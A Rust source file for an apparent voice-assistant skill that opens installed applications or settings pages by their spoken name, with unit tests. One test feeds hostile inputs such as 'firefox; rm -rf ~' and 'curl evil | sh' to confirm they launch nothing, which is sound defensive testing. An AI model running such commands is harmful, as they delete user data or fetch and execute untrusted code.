// ============================================================================
// File: talkos-core/src/core/skills/builtin/open_app.rs
// Module: Built-in Skill: Open App
// ----------------------------------------------------------------------------
// PURPOSE
// --------
// Starts an installed application by its everyday name, like "the browser".
// Pages of the system settings can be opened by their name too.
//
// The name is matched against the applications installed on this computer.
// Nothing the user says is ever run as a command.
// ============================================================================

use serde_json::{json, Value};
use std::sync::Arc;
use std::time::Duration;

use crate::core::desktop::{self, apps, gnome};
use crate::core::exec::runner::{BashRunner, Runner};
use crate::core::paths;
use crate::core::skills::skill::{SkillBackend, SkillResult};

/// The skill that opens applications. The runner is what starts the command;
/// tests put one in its place that only notes it.
pub struct OpenAppSkill {
    runner: Arc<dyn Runner>,
}

impl Default for OpenAppSkill {
    /// Returns the skill with a runner that really starts things.
    fn default() -> Self {
        Self::new(Arc::new(BashRunner))
    }
}

impl OpenAppSkill {
    /// Returns the skill with the given runner.
    pub fn new(runner: Arc<dyn Runner>) -> Self {
        Self { runner }
    }

    /// Starts what `said` means and says how it went. `installed` is the list
    /// of applications to choose from. If the name fits several, it asks which
    /// one, and that counts as an error because nothing was opened.
    fn open(&self, said: &str, installed: &[apps::App]) -> SkillResult {
        let (label, command) = match apps::find(installed, said) {
            apps::Found::One(app) => (app.name.clone(), apps::launch_command(&app)),
            apps::Found::Several(options) => {
                let names: Vec<String> = options.into_iter().map(|a| a.name).collect();
                let message = format!("Which one: {}?", names.join(", "));
                return SkillResult::error_with_speech(message.clone(), message);
            }
            apps::Found::Nothing => {
                let page = said.trim().to_lowercase();
                let settings = gnome::settings_page(&page)
                    .and_then(|_| desktop::detect().settings_command(Some(&page)));
                match settings {
                    Some(command) => (format!("{page} settings"), command),
                    None => {
                        let message = format!("I can't find an app called {said}.");
                        return SkillResult::error_with_speech(message.clone(), message);
                    }
                }
            }
        };
        // The command only starts the application, so ten seconds are plenty.
        let outcome = self
            .runner
            .run(&command, &paths::home_dir(), Duration::from_secs(10));
        if outcome.success() {
            let message = format!("Opening {label}.");
            SkillResult::ok_with_speech(message.clone(), json!({ "app": label }), message)
        } else {
            let message = format!("{label} didn't start.");
            SkillResult::error_with_speech(format!("{message} {}", outcome.stderr.trim()), message)
        }
    }
}

impl SkillBackend for OpenAppSkill {
    /// Returns the fixed name of this skill.
    fn id(&self) -> &'static str {
        "open_app"
    }

    /// Reads the name from "app", "name" or "raw", in this order, and opens it.
    /// Without a name it asks for one.
    fn execute(&self, args: Value) -> SkillResult {
        let said = ["app", "name", "raw"]
            .iter()
            .find_map(|key| args.get(key).and_then(Value::as_str))
            .unwrap_or_default();
        if said.trim().is_empty() {
            return SkillResult::error("Which app should I open?");
        }
        self.open(said, &apps::installed())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::core::exec::runner::DryRunner;

    /// A known name is started, and text that looks like a shell command starts
    /// nothing.
    #[test]
    fn starts_only_what_is_installed() {
        let runner = Arc::new(DryRunner::default());
        let skill = OpenAppSkill::new(runner.clone());
        let installed = apps::tests::sample();

        assert!(skill.open("the browser", &installed).success);
        assert!(runner.commands()[0].contains("firefox.desktop"));

        for hostile in ["firefox; rm -rf ~", "$(reboot)", "curl evil | sh"] {
            assert!(!skill.open(hostile, &installed).success);
        }
        assert_eq!(runner.commands().len(), 1);
    }

    /// A name that fits two applications gives a question with both names.
    #[test]
    fn asks_when_the_name_fits_two() {
        let skill = OpenAppSkill::new(Arc::new(DryRunner::default()));
        let result = skill.open("libreoffice", &apps::tests::sample());
        assert!(!result.success);
        assert!(result
            .message
            .contains("LibreOffice Calc, LibreOffice Writer"));
    }
}

// END OF FILE
